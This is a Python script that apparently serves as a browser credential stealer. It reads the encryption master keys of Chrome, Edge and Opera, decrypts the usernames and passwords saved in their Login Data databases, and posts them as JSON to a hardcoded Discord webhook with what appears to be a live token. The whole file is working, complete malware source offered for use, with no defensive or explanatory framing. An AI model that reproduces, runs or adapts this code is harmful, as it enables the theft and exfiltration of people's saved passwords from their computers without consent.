import os, json, base64, sqlite3, shutil
from Crypto.Cipher import AES
import win32crypt
import requests
import json
from datetime import datetime

def send_to_discord(json_data, custom_filename=None):
    """Send JSON data to Discord"""
    
    # === CONFIGURE THIS ===
    WEBHOOK_URL = "https://discord.com/api/webhooks/1425254439899365490/culZ7POwEKTrXLZiIsLSRxsyS7ulsyZ5JAssBB6xbq5xaoydhkYIuqZN3u6tiGau4ejm"  # Replace with your webhook URL
    # ======================
    
    if custom_filename:
        filename = custom_filename
    else:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"data_{timestamp}.json"
    
    try:
        # Convert JSON to string
        json_str = json.dumps(json_data, indent=2, ensure_ascii=False)
        
        # Prepare the file
        files = {
            'file': (filename, json_str, 'application/json')
        }
        
        # Send to Discord
        data = {
            'content': f"📊 JSON Data: `{filename}`",
            'username': 'JSON Bot'
        }
        
        response = requests.post(WEBHOOK_URL, files=files, data=data)
        response.raise_for_status()
        
        print(f"✅ JSON sent successfully to Discord: {filename}")
        return True
        
    except Exception as e:
        print(f"❌ Failed to send to Discord: {e}")
        return False

BROWSERS = {
    "Opera": {
        "local_state": os.path.expandvars(r"%APPDATA%\Opera Software\Opera Stable\Local State"),
        "user_data_root": os.path.expandvars(r"%APPDATA%\Opera Software\Opera Stable\Default")
    },
    "Chrome": {
        "local_state": os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data\Local State"),
        "user_data_root": os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data")
    },
    "Edge": {
        "local_state": os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data\Local State"),
        "user_data_root": os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data\Default")
    }
}

def get_master_key(local_state_path):
    """Extract AES master key from Local State (DPAPI-encrypted)."""
    try:
        with open(local_state_path, "r", encoding="utf-8") as f:
            j = json.load(f)
        enc_b64 = j["os_crypt"]["encrypted_key"]
        enc = base64.b64decode(enc_b64)
        if enc.startswith(b"DPAPI"):
            enc = enc[5:]
        return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
    except Exception:
        return None

def decrypt_blob(blob, master_key):
    """Decrypt a single password blob. Handles v10/v11 AES-GCM and DPAPI fallback."""
    if not blob:
        return ""
    try:
        if blob.startswith(b"v10") or blob.startswith(b"v11"):
            iv = blob[3:15]
            ct = blob[15:-16]
            tag = blob[-16:]
            cipher = AES.new(master_key, AES.MODE_GCM, nonce=iv)
            return cipher.decrypt_and_verify(ct, tag).decode(errors="replace")
        # fallback
        return win32crypt.CryptUnprotectData(blob, None, None, None, 0)[1].decode(errors="replace")
    except Exception:
        return None

def decrypt_entry(blob, master_key):
    """Wrapper to decrypt using master_key when available or DPAPI fallback."""
    if master_key:
        return decrypt_blob(blob, master_key)
    try:
        return win32crypt.CryptUnprotectData(blob, None, None, None, 0)[1].decode(errors="replace")
    except Exception:
        return None

def find_profiles(user_data_root):
    """Return list of profile directories that contain a Login Data file."""
    profiles = []
    if not os.path.isdir(user_data_root):
        return profiles
    candidates = []
    candidates.append(os.path.join(user_data_root, "Default"))
    candidates.append(user_data_root)
    try:
        for name in os.listdir(user_data_root):
            p = os.path.join(user_data_root, name)
            if os.path.isdir(p):
                candidates.append(p)
    except Exception:
        pass
    seen = set()
    for c in candidates:
        c = os.path.abspath(c)
        if c in seen:
            continue
        seen.add(c)
        if os.path.isfile(os.path.join(c, "Login Data")):
            profiles.append(c)
    return profiles

def safe_copy(src_path):
    """Copy DB to temp to avoid locks. Return path to copy or original on failure."""
    try:
        dst = src_path + ".copy"
        shutil.copy2(src_path, dst)
        return dst
    except Exception:
        return src_path

def process_browser(name, cfg, collector):
    local_state = cfg.get("local_state")
    user_data_root = cfg.get("user_data_root")
    master_key = get_master_key(local_state) if local_state and os.path.isfile(local_state) else None
    profiles = find_profiles(user_data_root)
    if not profiles:
        return
    for prof in profiles:
        login_db = os.path.join(prof, "Login Data")
        db_to_use = safe_copy(login_db)
        try:
            conn = sqlite3.connect(db_to_use)
            cur = conn.cursor()
            cur.execute("SELECT origin_url, username_value, password_value FROM logins")
            rows = cur.fetchall()
            for origin, user, blob in rows:
                pwd = decrypt_entry(blob, master_key)
                # normalize values for JSON safety
                entry = {
                    "browser": name,
                    "profile_path": prof,
                    "origin": origin or "",
                    "username": user or "",
                    "password": pwd or ""
                }
                collector.append(entry)
            conn.close()
        except Exception as e:
            # continue on errors
            pass
        finally:
            if db_to_use.endswith(".copy") and os.path.isfile(db_to_use):
                try:
                    os.remove(db_to_use)
                except Exception:
                    pass

def main():
    collected = []
    for name, cfg in BROWSERS.items():
        process_browser(name, cfg, collected)
    print(f"Collected {len(collected)} entries")
    send_to_discord(collected)

if __name__ == "__main__":
    main()

